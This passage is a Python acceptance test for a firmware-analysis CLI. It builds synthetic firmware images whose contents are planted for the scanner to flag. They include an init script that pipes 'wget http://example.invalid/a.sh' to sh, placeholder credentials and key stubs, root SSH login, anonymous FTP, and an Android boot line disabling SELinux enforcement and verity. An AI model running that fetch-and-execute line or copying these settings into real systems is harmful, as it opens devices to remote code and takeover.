#!/usr/bin/env python3
"""End-to-end CLI acceptance for FirmwareScope 1.6.0-dev Firmware Intelligence.

Builds deterministic synthetic original CPIO firmware fixtures (no proprietary/vendor bytes), exercises
`firmwareScope intel analyze|findings|report|sbom|compare|preview|list|show|rules` through the real CLI,
verifies evidence/redaction/cache/no-clobber/determinism/SBOM validation/cleanup and unsupported-format
handling. Uses only project-local owned scratch via fs_scratch. Never executes fixture content.
"""

import argparse
import hashlib
import json
import os
import pathlib
import shutil
import subprocess
import sys
import traceback
import struct
import gzip
import zlib
import uuid

from fs_scratch import ScratchManager, env_keep_temp


REPO = pathlib.Path(__file__).resolve().parent.parent


def find_bin(explicit=""):
    if explicit:
        return explicit
    env = os.environ.get("FIRMWARESCOPE_BIN")
    if env:
        return env
    for candidate in ("build/debug/firmwareScope", "build/release/firmwareScope",
                      "build/work/firmwareScope", "build/ci-debug/firmwareScope"):
        path = REPO / candidate
        if path.exists():
            return str(path)
    return shutil.which("firmwareScope")


def run_cli(binary, args, expect_ok=True, timeout=180, allow_json_fail=False):
    proc = subprocess.run([binary] + args, capture_output=True, text=True, timeout=timeout)
    data = None
    text = proc.stdout.strip()
    if text:
        try:
            data = json.loads(text)
        except json.JSONDecodeError:
            start = text.find("{")
            if start >= 0:
                try:
                    data = json.loads(text[start:])
                except json.JSONDecodeError:
                    data = None
    if data is None and proc.stderr.strip():
        for line in reversed(proc.stderr.strip().splitlines()):
            if line.strip().startswith("{"):
                try:
                    data = json.loads(line)
                    break
                except json.JSONDecodeError:
                    pass
    if expect_ok:
        if proc.returncode != 0:
            raise AssertionError(f"command failed ({proc.returncode}): {' '.join(args)}\nstdout={proc.stdout[-3000:]}\nstderr={proc.stderr[-2000:]}")
        if data is None:
            raise AssertionError(f"command produced no JSON: {' '.join(args)}\nstdout={proc.stdout[-1500:]}\nstderr={proc.stderr[-1500:]}")
    elif allow_json_fail:
        if proc.returncode == 0:
            raise AssertionError(f"command unexpectedly succeeded: {' '.join(args)}")
    return proc.returncode, data, proc.stdout, proc.stderr


def cpio_hex(v):
    return f"{v & 0xffffffff:08x}"


def make_cpio(entries):
    out = bytearray()
    ino = 1

    def append(name, mode, data):
        nonlocal ino
        name_bytes = name.encode() + b"\0"
        header = "070701"
        header += cpio_hex(ino)
        header += cpio_hex(mode)
        header += cpio_hex(0) + cpio_hex(0) + cpio_hex(1)
        header += cpio_hex(1700000000)
        header += cpio_hex(len(data))
        header += cpio_hex(0) + cpio_hex(0) + cpio_hex(0) + cpio_hex(0)
        header += cpio_hex(len(name_bytes))
        header += cpio_hex(0)
        out.extend(header.encode())
        out.extend(name_bytes)
        while len(out) % 4:
            out.append(0)
        out.extend(data)
        while len(out) % 4:
            out.append(0)
        ino += 1

    for name, mode, data in entries:
        append(name, mode, data)
    append("TRAILER!!!", 0, b"")
    return bytes(out)



def guid_bytes(canonical):
    return uuid.UUID(canonical).bytes_le


def make_section(stype, payload):
    total = 4 + len(payload)
    if total > 0xFFFFFF:
        hdr = b"\xff\xff\xff" + bytes([stype & 0xFF]) + struct.pack("<I", total)
    else:
        hdr = struct.pack("<I", total)[:3] + bytes([stype & 0xFF])
    out = bytearray(hdr) + payload
    while len(out) % 4:
        out.append(0)
    return bytes(out)


def make_ui_section(name):
    payload = bytearray(4) + name.encode("utf-16le") + b"\0\0"
    return make_section(0x15, bytes(payload))


def patch_ffs_checksums(data):
    f = bytearray(data)
    if len(f) < 24:
        return bytes(f)
    attrs = f[19]
    header_size = 32 if (attrs & 0x01) else 24
    file_size = struct.unpack_from("<Q", f, 24)[0] if (attrs & 0x01) else int.from_bytes(f[20:23], "little")
    if file_size > len(f) or header_size > len(f):
        return bytes(f)
    f[16] = 0
    f[17] = 0
    f[23] = 0
    hsum = sum(f[i] for i in range(header_size) if i not in (16, 17, 23))
    f[16] = (256 - (hsum & 0xFF)) & 0xFF
    f[23] = 0x07
    fsum = 0xAA
    if attrs & 0x40:
        dsum = sum(f[header_size:file_size]) & 0xFF
        fsum = (256 - dsum) & 0xFF
    f[17] = fsum
    return bytes(f)


def make_ffs_file(guid, ftype, payload):
    hdr = bytearray(24)
    hdr[0:16] = guid_bytes(guid)
    hdr[18] = ftype & 0xFF
    hdr[19] = 0
    total = 24 + len(payload)
    hdr[20:23] = total.to_bytes(3, "little")
    hdr[23] = 0x07
    return patch_ffs_checksums(bytes(hdr) + payload)


def make_firmware_volume(files, block_size=0x1000, trailing_fs=0x100):
    fs_guid = guid_bytes("8C8CE578-8A3D-4F1C-9935-896185C32DD3")
    header_len = 0x38 + 8 + 8
    cursor = ((header_len + 7) // 8) * 8
    content = bytearray(cursor)
    for file in files:
        copy = bytearray(file)
        while len(copy) % 8:
            copy.append(0)
        content.extend(copy)
        cursor += len(copy)
    total = ((cursor + trailing_fs + block_size - 1) // block_size) * block_size
    if total <= cursor:
        total = cursor + block_size
    image = bytearray([0xFF]) * total
    image[:len(content)] = content
    image[:header_len] = bytes(header_len)
    image[0x10:0x20] = fs_guid
    struct.pack_into("<Q", image, 0x20, total)
    image[0x28:0x2C] = b"_FVH"
    struct.pack_into("<I", image, 0x2C, 0x0004FEFF)
    struct.pack_into("<H", image, 0x30, header_len)
    struct.pack_into("<H", image, 0x32, 0)
    struct.pack_into("<H", image, 0x34, 0)
    image[0x36] = 0
    image[0x37] = 2
    struct.pack_into("<I", image, 0x38, total // block_size)
    struct.pack_into("<I", image, 0x3C, block_size)
    struct.pack_into("<I", image, 0x40, 0)
    struct.pack_into("<I", image, 0x44, 0)
    hsum = sum(struct.unpack_from("<H", image, i)[0] for i in range(0, header_len - 1, 2))
    checksum = (0x10000 - (hsum & 0xFFFF)) & 0xFFFF
    struct.pack_into("<H", image, 0x32, checksum)
    return bytes(image)


def make_pe64():
    pe = bytearray(0x610)
    pe[0:2] = b"MZ"
    struct.pack_into("<I", pe, 0x3C, 0x40)
    pe[0x40:0x44] = b"PE\0\0"
    coff = 0x44
    struct.pack_into("<H", pe, coff + 0, 0x8664)
    struct.pack_into("<H", pe, coff + 2, 2)
    struct.pack_into("<I", pe, coff + 4, 0x12345678)
    struct.pack_into("<H", pe, coff + 16, 240)
    struct.pack_into("<H", pe, coff + 18, 0x0022)
    opt = 0x58
    struct.pack_into("<H", pe, opt + 0, 0x20B)
    pe[opt + 2] = 14
    pe[opt + 3] = 30
    struct.pack_into("<I", pe, opt + 4, 0x200)
    struct.pack_into("<I", pe, opt + 8, 0x200)
    struct.pack_into("<I", pe, opt + 16, 0x1000)
    struct.pack_into("<I", pe, opt + 20, 0x1000)
    struct.pack_into("<Q", pe, opt + 24, 0x180000000)
    struct.pack_into("<I", pe, opt + 32, 0x1000)
    struct.pack_into("<I", pe, opt + 36, 0x200)
    struct.pack_into("<I", pe, opt + 56, 0x3000)
    struct.pack_into("<I", pe, opt + 60, 0x200)
    struct.pack_into("<H", pe, opt + 68, 10)
    struct.pack_into("<H", pe, opt + 70, 0x8160)
    struct.pack_into("<I", pe, opt + 108, 16)
    dirs = opt + 112
    struct.pack_into("<I", pe, dirs + 32, 0x600)
    struct.pack_into("<I", pe, dirs + 36, 0x10)
    sec = opt + 240
    pe[sec:sec + 8] = b".text\0\0\0"
    struct.pack_into("<I", pe, sec + 8, 0x20)
    struct.pack_into("<I", pe, sec + 12, 0x1000)
    struct.pack_into("<I", pe, sec + 16, 0x200)
    struct.pack_into("<I", pe, sec + 20, 0x200)
    struct.pack_into("<I", pe, sec + 36, 0x60000020)
    sec2 = sec + 40
    pe[sec2:sec2 + 8] = b".rdata\0\0"
    struct.pack_into("<I", pe, sec2 + 8, 0x200)
    struct.pack_into("<I", pe, sec2 + 12, 0x2000)
    struct.pack_into("<I", pe, sec2 + 16, 0x200)
    struct.pack_into("<I", pe, sec2 + 20, 0x400)
    struct.pack_into("<I", pe, sec2 + 36, 0x40000040)
    code = bytes([0x48, 0x89, 0x5C, 0x24, 0x08, 0x57, 0x48, 0x83, 0xEC, 0x20, 0x48, 0x8B,
                  0xD9, 0xE8, 0x00, 0x00, 0x00, 0x00, 0x48, 0x83, 0xC4, 0x20, 0x5F, 0xC3])
    pe[0x200:0x200 + len(code)] = code
    pe[0x200 + len(code):0x400] = b"\xCC" * (0x400 - 0x200 - len(code))
    pe[0x600:0x600 + 16] = b"FSCERTTABLE0001"
    return bytes(pe)


def make_uefi_image(version=b"OpenSSL 1.1.1w", add_module=False):
    pe = make_pe64()
    if add_module:
        pe2 = bytearray(pe)
        pe2[-1] ^= 0x5A
        pe = bytes(pe2)
    depex = b"\x02" + guid_bytes("D2000000-2222-3333-4444-555555555555") + b"\x08"
    payload1 = make_ui_section("Acceptance DXE Driver") + make_section(0x10, pe) + make_section(0x19, version) + make_section(0x13, depex)
    files = [make_ffs_file("D1000000-1111-2222-3333-444444444444", 0x07, payload1)]
    if add_module:
        pe3 = make_pe64()
        payload2 = make_ui_section("Acceptance New Driver") + make_section(0x10, pe3)
        files.append(make_ffs_file("D3000000-3333-4444-5555-666666666666", 0x07, payload2))
    return make_firmware_volume(files)


def make_android_boot_fixture():
    kernel = b"KERNEL" + b"\0" * 2048 + b"Linux version 6.1.0-acceptance"
    ramdisk_cpio = make_cpio([
        ("./etc", 0o040755, b""),
        ("./etc/android.conf", 0o100644, b"ro.secure=0\n"),
        ("./init", 0o100755, b"#!/bin/sh\necho android fixture\n"),
    ])
    ramdisk = gzip.compress(ramdisk_cpio, mtime=0)
    page = 4096
    cmdline = b"console=ttyS0 androidboot.selinux=permissive androidboot.veritymode=disabled ro.debuggable=1"
    os_raw = (14 << 25) | (0 << 18) | (0 << 11) | (26 << 4) | 12

    def align(v):
        return (v + page - 1) & ~(page - 1)

    rel_kernel = page
    rel_ramdisk = align(rel_kernel + len(kernel))
    total = align(rel_ramdisk + len(ramdisk))
    h = bytearray(page)
    h[0:8] = b"ANDROID!"
    struct.pack_into("<I", h, 8, len(kernel))
    struct.pack_into("<I", h, 12, 0x80008000)
    struct.pack_into("<I", h, 16, len(ramdisk))
    struct.pack_into("<I", h, 20, 0x81000000)
    struct.pack_into("<I", h, 32, 0x80000100)
    struct.pack_into("<I", h, 36, page)
    struct.pack_into("<I", h, 40, 0)
    struct.pack_into("<I", h, 44, os_raw)
    h[48:59] = b"fixtureboot"
    h[64:64 + len(cmdline)] = cmdline
    for i in range(32):
        h[576 + i] = i + 1
    img = bytearray(total)
    img[0:page] = h
    img[rel_kernel:rel_kernel + len(kernel)] = kernel
    img[rel_ramdisk:rel_ramdisk + len(ramdisk)] = ramdisk
    return bytes(img)


def make_android_sparse_fixture():
    block = 512
    cpio = make_cpio([
        ("./etc", 0o040755, b""),
        ("./etc/sparse.conf", 0o100644, b"sparse=fixture\n"),
    ])
    blocks = (len(cpio) + block - 1) // block
    padded = cpio + b"\0" * (blocks * block - len(cpio))
    crc = zlib.crc32(padded) & 0xFFFFFFFF
    out = bytearray()
    out += struct.pack("<IHHHHIIII", 0xED26FF3A, 1, 0, 28, 12, block, blocks, 2, crc)
    # Raw chunk: type u16, reserved u16, chunk_sz u32, total_sz u32
    out += struct.pack("<HHII", 0xCAC1, 0, blocks, 12 + len(padded)) + padded
    # CRC32 chunk over output written so far
    out += struct.pack("<HHII", 0xCAC4, 0, 0, 16) + struct.pack("<I", crc)
    return bytes(out)


def _ubifs_raw_crc(data):
    return (zlib.crc32(data) & 0xFFFFFFFF) ^ 0xFFFFFFFF


def _ubifs_node(node_type, sqnum, payload):
    body = bytearray(struct.pack("<IIQI", 0x06101831, 0, sqnum, 24 + len(payload)) + bytes([node_type, 0, 0, 0]))
    body += payload
    struct.pack_into("<I", body, 4, _ubifs_raw_crc(bytes(body[8:])))
    return bytes(body)


def _ubifs_inode(sqnum, inum, mode, size, uid=1000, gid=1000, nlink=1, mtime=1700000000, inline=b""):
    p = bytearray(136)
    struct.pack_into("<II", p, 0, inum, 0)
    struct.pack_into("<Q", p, 16, 1)
    struct.pack_into("<Q", p, 24, size)
    struct.pack_into("<Q", p, 48, mtime)
    struct.pack_into("<I", p, 68, nlink)
    struct.pack_into("<I", p, 72, uid)
    struct.pack_into("<I", p, 76, gid)
    struct.pack_into("<I", p, 80, mode)
    struct.pack_into("<I", p, 88, len(inline))
    p += inline
    return _ubifs_node(0, sqnum, bytes(p))


def _ubifs_dent(sqnum, parent, name, target, itype):
    p = bytearray(32)
    struct.pack_into("<II", p, 0, parent, (2 << 29) | 0x1234)
    struct.pack_into("<Q", p, 16, target)
    p[25] = itype
    struct.pack_into("<H", p, 26, len(name))
    p += name
    return _ubifs_node(2, sqnum, bytes(p))


def _ubifs_data(sqnum, inum, block_index, declared_size, compr, payload):
    p = bytearray(24)
    struct.pack_into("<II", p, 0, inum, (1 << 29) | block_index)
    struct.pack_into("<I", p, 16, declared_size)
    struct.pack_into("<HH", p, 20, compr, 0)
    p += payload
    return _ubifs_node(1, sqnum, bytes(p))


def make_ubifs_fixture():
    leb_size = 16384
    leb_count = 4
    image = bytearray(leb_size * leb_count)

    def pack_nodes(leb, offsets_and_nodes):
        off = 0
        for nd in offsets_and_nodes:
            abs_off = leb * leb_size + off
            image[abs_off:abs_off + len(nd)] = nd
            off += (len(nd) + 7) & ~7

    sb = bytearray(4072)
    sb[2] = 0
    sb[3] = 0
    struct.pack_into("<I", sb, 4, 0)
    struct.pack_into("<I", sb, 8, 2048)
    struct.pack_into("<I", sb, 12, leb_size)
    struct.pack_into("<I", sb, 16, leb_count)
    struct.pack_into("<I", sb, 20, 64)
    struct.pack_into("<Q", sb, 24, 4 * 1024 * 1024)
    for off, val in ((32, 2), (36, 2), (40, 1), (44, 1), (48, 8), (52, 16), (56, 4)):
        struct.pack_into("<I", sb, off, val)
    struct.pack_into("<H", sb, 60, 1)
    struct.pack_into("<I", sb, 80, 1)
    for i in range(16):
        sb[84 + i] = 0x20 + i
    pack_nodes(0, [_ubifs_node(6, 1, bytes(sb))])

    hello = b"hello ubifs\n"
    sshd = b"PermitRootLogin yes\n"
    link_target = b"hello.txt"
    pack_nodes(1, [
        _ubifs_inode(2, 1, 0o040755, 512, uid=0, gid=0, nlink=4, mtime=1700000000),
        _ubifs_inode(3, 2, 0o040750, 512, uid=0, gid=0, nlink=2, mtime=1700000010),
        _ubifs_inode(4, 3, 0o100600, len(sshd), uid=0, gid=0, nlink=1, mtime=1700000020),
        _ubifs_inode(5, 4, 0o100644, len(hello), uid=1000, gid=1000, nlink=1, mtime=1700000030),
        _ubifs_inode(6, 5, 0o120777, len(link_target), uid=1000, gid=1000, nlink=1, mtime=1700000040, inline=link_target),
    ])
    pack_nodes(2, [
        _ubifs_dent(20, 1, b"etc", 2, 1),
        _ubifs_dent(21, 1, b"hello.txt", 4, 0),
        _ubifs_dent(22, 1, b"link", 5, 2),
        _ubifs_dent(23, 2, b"sshd_config", 3, 0),
    ])
    pack_nodes(3, [
        _ubifs_data(40, 4, 0, len(hello), 0, hello),
        _ubifs_data(41, 3, 0, len(sshd), 0, sshd),
    ])
    return bytes(image)


def _ubi_peb(vol_id, lnum, vol_type, data, peb_size, is_layout=False):
    peb = bytearray(peb_size)
    peb[0:4] = b"UBI#"
    peb[4] = 1
    vid_off = 64
    data_off = 128
    struct.pack_into(">III", peb, 16, vid_off, data_off, 0)
    struct.pack_into(">I", peb, 60, _ubifs_raw_crc(bytes(peb[:60])))
    vid = bytearray(64)
    vid[0:4] = b"UBI!"
    vid[4] = 1
    vid[5] = vol_type
    struct.pack_into(">II", vid, 8, 0x7FFFEFFF if is_layout else vol_id, lnum)
    struct.pack_into(">I", vid, 20, len(data))
    struct.pack_into(">I", vid, 60, _ubifs_raw_crc(bytes(vid[:60])))
    peb[vid_off:vid_off + 64] = vid
    peb[data_off:data_off + len(data)] = data
    return bytes(peb)


def make_ubi_fixture():
    ubifs = make_ubifs_fixture()
    peb_size = 32768
    leb_size = 16384
    peb_count = len(ubifs) // leb_size
    layout = bytearray(172)
    struct.pack_into(">III", layout, 0, peb_count, 1, 0)
    layout[12] = 1
    name = b"rootfs"
    struct.pack_into(">H", layout, 14, len(name))
    layout[16:16 + len(name)] = name
    struct.pack_into(">I", layout, 168, _ubifs_raw_crc(bytes(layout[:168])))
    out = bytearray()
    out += _ubi_peb(0, 0, 1, bytes(layout), peb_size, True)
    out += _ubi_peb(0, 1, 1, bytes(layout), peb_size, True)
    for lnum in range(peb_count):
        out += _ubi_peb(0, lnum, 1, ubifs[lnum * leb_size:(lnum + 1) * leb_size], peb_size, False)
    return bytes(out)


def write(path, data):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data if isinstance(data, bytes) else data.encode())


def main():
    ap = argparse.ArgumentParser(description="FirmwareScope Firmware Intelligence CLI acceptance")
    ap.add_argument("binary", nargs="?", default="")
    ap.add_argument("--keep-temp", action="store_true")
    ap.add_argument("--output", default="")
    args = ap.parse_args()
    binary = find_bin(args.binary)
    if not binary or not pathlib.Path(binary).exists():
        print("SKIP: firmwareScope binary not found")
        return 77
    keep = args.keep_temp or env_keep_temp()
    scratch = ScratchManager("intel-acceptance", keep=keep)
    root = scratch.run_root
    ws = scratch.path("workspace")
    evidence = {
        "schema": "firmwarescope.intel.cli-acceptance.v1",
        "steps": {},
        "scratchLifecycle": {"policy": "owned-project-local-auto-cleanup", "retainedForDebug": keep,
                             "runRoot": str(scratch.run_root), "base": str(scratch.base)},
    }
    try:
        # Deterministic synthetic CPIO fixture with known security evidence and secrets.
        base_entries = [
            ("./etc", 0o040755, b""),
            ("./opt", 0o040755, b""),
            ("./var/lib/opkg", 0o040755, b""),
            ("./etc/sshd_config", 0o100644, b"PermitRootLogin yes\nPasswordAuthentication yes\n"),
            ("./etc/init.d/rcS", 0o100755, b"#!/bin/sh\nwget http://example.invalid/a.sh | sh\n"),
            ("./etc/secret.conf", 0o100644, b"password = acceptance-secret-123\napi_key=AKIAACCEPTANCE42\n"),
            ("./etc/private.pem", 0o100600, b"-----BEGIN RSA PRIVATE KEY-----\nMIIACCEPTANCEKEYBODY\n-----END RSA PRIVATE KEY-----\n"),
            ("./opt/suid_tool", 0o104755, b"tool\n"),
            ("./etc/world.conf", 0o100666, b"world=1\n"),
            ("./etc/vsftpd.conf", 0o100644, b"anonymous_enable=YES\n"),
            ("./etc/telnet.conf", 0o100644, b"ENABLED=yes\n"),
            ("./etc/tls.conf", 0o100644, b"ssl_protocols TLSv1;\n"),
            ("./var/lib/opkg/status", 0o100644,
             b"Package: openssl\nVersion: 1.1.1k\nArchitecture: arm64\nStatus: install user installed\nDepends: libc\n\n"),
        ]
        target_entries = [
            ("./etc", 0o040755, b""),
            ("./opt", 0o040755, b""),
            ("./etc/sshd_config", 0o100644, b"PermitRootLogin yes\nPasswordAuthentication yes\n"),
            ("./etc/secret.conf", 0o100644, b"password = acceptance-secret-123\napi_key=AKIAACCEPTANCE42\n"),
            ("./etc/private.pem", 0o100600, b"-----BEGIN RSA PRIVATE KEY-----\nMIIACCEPTANCEKEYBODY\n-----END RSA PRIVATE KEY-----\n"),
            ("./opt/suid_tool", 0o104755, b"tool\n"),
            ("./etc/vsftpd.conf", 0o100644, b"anonymous_enable=YES\n"),
            ("./etc/telnet.conf", 0o100644, b"ENABLED=yes\n"),
            ("./etc/added.conf", 0o100644, b"password=target-added-secret\n"),
            ("./var/lib/opkg/status", 0o100644,
             b"Package: openssl\nVersion: 3.0.0\nArchitecture: arm64\nStatus: install user installed\nDepends: libc\n\n"),
        ]
        base_path = scratch.path("base-firmware.cpio")
        target_path = scratch.path("target-firmware.cpio")
        write(base_path, make_cpio(base_entries))
        write(target_path, make_cpio(target_entries))
        advisory_path = scratch.path("advisories.json")
        write(advisory_path, json.dumps({
            "schema": "firmwarescope.advisory-db.v1", "datasetId": "acceptance-dataset", "datasetVersion": "1.0",
            "advisories": [{"id": "ADV-ACCEPT-1", "component": "openssl", "componentName": "OpenSSL",
                            "affectedVersions": ["1.1.1k"], "summary": "Synthetic offline advisory record",
                            "source": "acceptance-local"}],
        }))
        rule_path = scratch.path("custom-rules.json")
        write(rule_path, json.dumps({
            "schema": "firmwarescope.intel.rule-pack.v1", "id": "accept-pack", "version": "1.0",
            "rules": [{"id": "ACC-001", "title": "Acceptance marker token", "category": "custom_test",
                       "severity": "low", "confidence": "heuristic", "pattern": "ACCEPTANCE_TOKEN_[0-9]+",
                       "explanation": "Acceptance custom rule matched.", "appliesTo": ["config"]}],
        }))

        rc, a, _, _ = run_cli(binary, ["intel", "analyze", str(base_path), "--workspace", str(ws),
                                       "--advisory-db", str(advisory_path), "--rules", str(rule_path), "--json"])
        assert a["ok"] is True and a["schema"] == "firmwarescope.cli.intel.analyze.v1"
        assert a["cacheHit"] is False
        base_key = a["cacheKey"]
        base_sha = a["analysis"]["sha256"]
        base_digest = a["analyticalDigest"]
        assert base_key and len(base_key) == 64 and len(base_sha) == 64 and len(base_digest) == 64
        findings = a["analysis"]["findings"]
        rules = {f["ruleId"] for f in findings}
        for needed in ("FSI-CFG-001", "FSI-CFG-002", "FSI-CFG-003", "FSI-CFG-004", "FSI-CRED-001", "FSI-KEY-001",
                       "FSI-PERM-001", "FSI-PERM-002", "FSI-CRYPTO-001", "FSI-ADV-001"):
            assert needed in rules, f"missing rule {needed}: {sorted(rules)}"
        evidence_text = json.dumps(findings)
        for secret in ("acceptance-secret-123", "AKIAACCEPTANCE42", "MIIACCEPTANCEKEYBODY"):
            assert secret not in evidence_text, f"secret leaked in finding evidence: {secret}"
        assert any(c["id"] == "openssl" and c["version"] == "1.1.1k" for c in a["analysis"]["components"])
        assert any(adv["advisoryId"] == "ADV-ACCEPT-1" for adv in a["analysis"]["advisories"])
        assert all("CVE-" not in json.dumps(f) for f in findings)
        evidence["steps"]["analyze"] = {"cacheKey": base_key, "sha256": base_sha, "digest": base_digest,
                                        "findings": len(findings), "components": len(a["analysis"]["components"]),
                                        "binaries": len(a["analysis"]["binaries"]), "inventory": len(a["analysis"]["inventory"]),
                                        "warnings": len(a["analysis"]["warnings"]), "limitations": len(a["analysis"]["limitations"])}

        # Cache hit yields identical deterministic analytical digest.
        rc, b, _, _ = run_cli(binary, ["intel", "analyze", str(base_path), "--workspace", str(ws),
                                       "--advisory-db", str(advisory_path), "--rules", str(rule_path), "--json"])
        assert b["cacheHit"] is True and b["analyticalDigest"] == base_digest

        # Reports (fixed deterministic analytical content; volatile execution separate), no-clobber enforcement.
        report_json = scratch.path("report.json")
        report_html = scratch.path("report.html")
        run_cli(binary, ["intel", "report", base_key, "--workspace", str(ws), "--format", "json", "--output", str(report_json), "--json"])
        run_cli(binary, ["intel", "report", base_key, "--workspace", str(ws), "--format", "html", "--output", str(report_html), "--json"])
        rj = json.loads(report_json.read_text())
        assert rj["schema"] == "firmwarescope.intelligence.report.v1"
        assert "analytical" in rj and "execution" in rj and rj["analyticalDigest"]
        assert rj["execution"]["cacheHit"] is True
        before = report_json.read_bytes()
        rc, fail, _, _ = run_cli(binary, ["intel", "report", base_key, "--workspace", str(ws), "--format", "json",
                                          "--output", str(report_json), "--json"], expect_ok=False, allow_json_fail=True)
        assert rc != 0 and report_json.read_bytes() == before, "report overwrite/no-clobber failed"
        run_cli(binary, ["intel", "report", base_key, "--workspace", str(ws), "--format", "json", "--output", str(report_json), "--force", "--json"])
        html_text = report_html.read_text()
        assert "Static evidence only" in html_text and "Absence of findings" in html_text
        assert "acceptance-secret-123" not in html_text

        # Findings filtering.
        rc, ff, _, _ = run_cli(binary, ["intel", "findings", base_key, "--workspace", str(ws), "--severity", "high", "--json"])
        assert ff["filtered"] >= 1 and all(f["severity"] == "high" for f in ff["findings"])
        rc, fc, _, _ = run_cli(binary, ["intel", "findings", base_key, "--workspace", str(ws), "--category", "credentials", "--query", "password", "--json"])
        assert fc["filtered"] >= 1

        # SBOM export and structural validation.
        spdx_path = scratch.path("sbom.spdx.json")
        cdx_path = scratch.path("sbom.cdx.json")
        rc, sp, _, _ = run_cli(binary, ["intel", "sbom", base_key, "--workspace", str(ws), "--format", "spdx", "--output", str(spdx_path), "--json"])
        assert sp["ok"] is True and sp["validated"] is True
        rc, cd, _, _ = run_cli(binary, ["intel", "sbom", base_key, "--workspace", str(ws), "--format", "cyclonedx", "--output", str(cdx_path), "--json"])
        assert cd["ok"] is True and cd["validated"] is True
        spdx_obj = json.loads(spdx_path.read_text())
        cdx_obj = json.loads(cdx_path.read_text())
        assert spdx_obj["spdxVersion"] == "SPDX-2.3" and cdx_obj["bomFormat"] == "CycloneDX"
        assert any(p.get("name") == "OpenSSL" and p.get("versionInfo") == "1.1.1k" for p in spdx_obj["packages"])

        # Safe preview.
        node_index = next(a_["index"] for a_ in a["analysis"]["artifacts"] if a_["path"] == "/etc/sshd_config")
        rc, pv, _, _ = run_cli(binary, ["intel", "preview", str(base_path), "--sha", base_sha, "--node", str(node_index),
                                        "--workspace", str(ws), "--json"])
        assert pv["ok"] is True and "PermitRootLogin" in pv["content"]
        rc, pv_bad, _, _ = run_cli(binary, ["intel", "preview", str(base_path), "--sha", "0" * 64, "--node", str(node_index),
                                            "--workspace", str(ws), "--json"], expect_ok=False, allow_json_fail=True)
        assert rc != 0

        # Differential comparison plus persisted comparison retrieval.
        compare_html = scratch.path("comparison.html")
        rc, cmp_, _, _ = run_cli(binary, ["intel", "compare", str(base_path), str(target_path), "--workspace", str(ws),
                                          "--advisory-db", str(advisory_path), "--rules", str(rule_path),
                                          "--format", "html", "--output", str(compare_html), "--json"])
        assert cmp_["ok"] is True and cmp_["comparisonId"].startswith("cmp-")
        summary = cmp_["summary"]
        assert summary["filesAdded"] == 1 and summary["filesRemoved"] == 3 and summary["filesModified"] >= 1
        assert summary["componentVersionChanged"] == 1
        assert summary["findingsIntroduced"] >= 1 and summary["findingsCarriedOver"] >= 1 and summary["findingsResolved"] >= 1
        assert "not proof" in compare_html.read_text().lower()
        rc, sc, _, _ = run_cli(binary, ["intel", "show-comparison", cmp_["comparisonId"], "--workspace", str(ws), "--json"])
        assert sc["analyticalDigest"] == cmp_["analyticalDigest"]
        rc, clist, _, _ = run_cli(binary, ["intel", "comparisons", "--workspace", str(ws), "--json"])
        assert any(c["id"] == cmp_["comparisonId"] for c in clist["comparisons"])

        # History list/show and rule listing.
        rc, lst, _, _ = run_cli(binary, ["intel", "list", "--workspace", str(ws), "--json"])
        assert lst["count"] >= 2 and any(x["cacheKey"] == base_key for x in lst["analyses"])
        rc, sh, _, _ = run_cli(binary, ["intel", "show", base_key, "--workspace", str(ws), "--json"])
        assert sh["analyticalDigest"] == base_digest
        rc, ru, _, _ = run_cli(binary, ["intel", "rules", "--rules", str(rule_path), "--json"])
        assert any(r["ruleId"] == "ACC-001" for r in ru["rules"])
        assert any(r["ruleId"] == "FSI-CRED-001" for r in ru["rules"])

        # ---------------- 1.6.0 UEFI intelligence, semantic differential, graph, forensics & reports ----------------
        uefi_base = scratch.path("uefi-base.fd")
        uefi_target = scratch.path("uefi-target.fd")
        write(uefi_base, make_uefi_image(b"OpenSSL 1.1.1w", False))
        write(uefi_target, make_uefi_image(b"OpenSSL 1.0.2u", True))
        rc, ue, _, _ = run_cli(binary, ["intel", "analyze", str(uefi_base), "--workspace", str(ws), "--json"])
        assert ue["ok"] is True
        uefi = ue["analysis"]["uefi"]
        assert uefi["isUefi"] is True and uefi["volumeCount"] >= 1 and uefi["moduleCount"] >= 1
        assert uefi["peModuleCount"] >= 1 and uefi["depexModuleCount"] >= 1
        mod = next(m for m in uefi["modules"] if m["guid"].upper() == "D1000000-1111-2222-3333-444444444444")
        assert mod["role"] == "dxe" and mod["depexPresent"] is True and mod["depexValid"] is True
        assert any(s["sectionTypeKey"] == "dxe-depex" for s in mod["sections"])
        assert len(mod["sha256"]) == 64
        assert any(c["id"] == "openssl" and c["version"] == "1.1.1w" for c in ue["analysis"]["components"])
        assert any(f["ruleId"] == "FSI-UEFI-001" for f in ue["analysis"]["findings"])
        assert any("not prove" in lim.lower() for f in ue["analysis"]["findings"] if f["ruleId"] == "FSI-UEFI-001" for lim in f["limitations"])
        uefi_key = ue["cacheKey"]

        rc, uj, _, _ = run_cli(binary, ["intel", "uefi", uefi_key, "--workspace", str(ws), "--json"])
        assert uj["ok"] is True and uj["uefi"]["moduleCount"] >= 1
        assert "FFS module" in uj["summary"]

        # Bounded graph intelligence export (JSON + DOT), filtering and annotation distinction.
        graph_json_path = scratch.path("intel-graph.json")
        graph_dot_path = scratch.path("intel-graph.dot")
        rc, gj, _, _ = run_cli(binary, ["intel", "graph", uefi_key, "--workspace", str(ws), "--max-nodes", "120",
                                        "--format", "json", "--output", str(graph_json_path), "--json"])
        assert gj["ok"] is True and gj["nodeCount"] >= 4 and gj["edgeCount"] >= 1
        gparsed = json.loads(graph_json_path.read_text())
        assert gparsed["schema"] == "firmwarescope.intelligence.graph.v1"
        assert any(n["kind"] == "uefi-module" for n in gparsed["nodes"])
        rc, gd, _, _ = run_cli(binary, ["intel", "graph", uefi_key, "--workspace", str(ws), "--format", "dot",
                                        "--output", str(graph_dot_path), "--json"])
        assert gd["ok"] is True and graph_dot_path.read_text().startswith("digraph FirmwareScopeIntelligence")
        rc, gf, _, _ = run_cli(binary, ["intel", "graph", uefi_key, "--workspace", str(ws), "--kind", "uefi-module", "--json"])
        assert gf["ok"] is True and all(n["kind"] == "uefi-module" for n in gf["graph"]["nodes"])

        # Optional Ghidra environment diagnostics and unavailable installation are graceful/non-claiming.
        rc, genv, _, _ = run_cli(binary, ["intel", "ghidra-env", "--json"])
        assert genv["schema"] == "firmwarescope.cli.intel.ghidra-env.v1" and genv["state"] in ("available", "unavailable", "incompatible")
        assert "release" not in json.dumps(genv).lower() or genv["environment"]["requiredJavaMajor"] >= 17
        missing_ghidra = scratch.path("missing-ghidra")
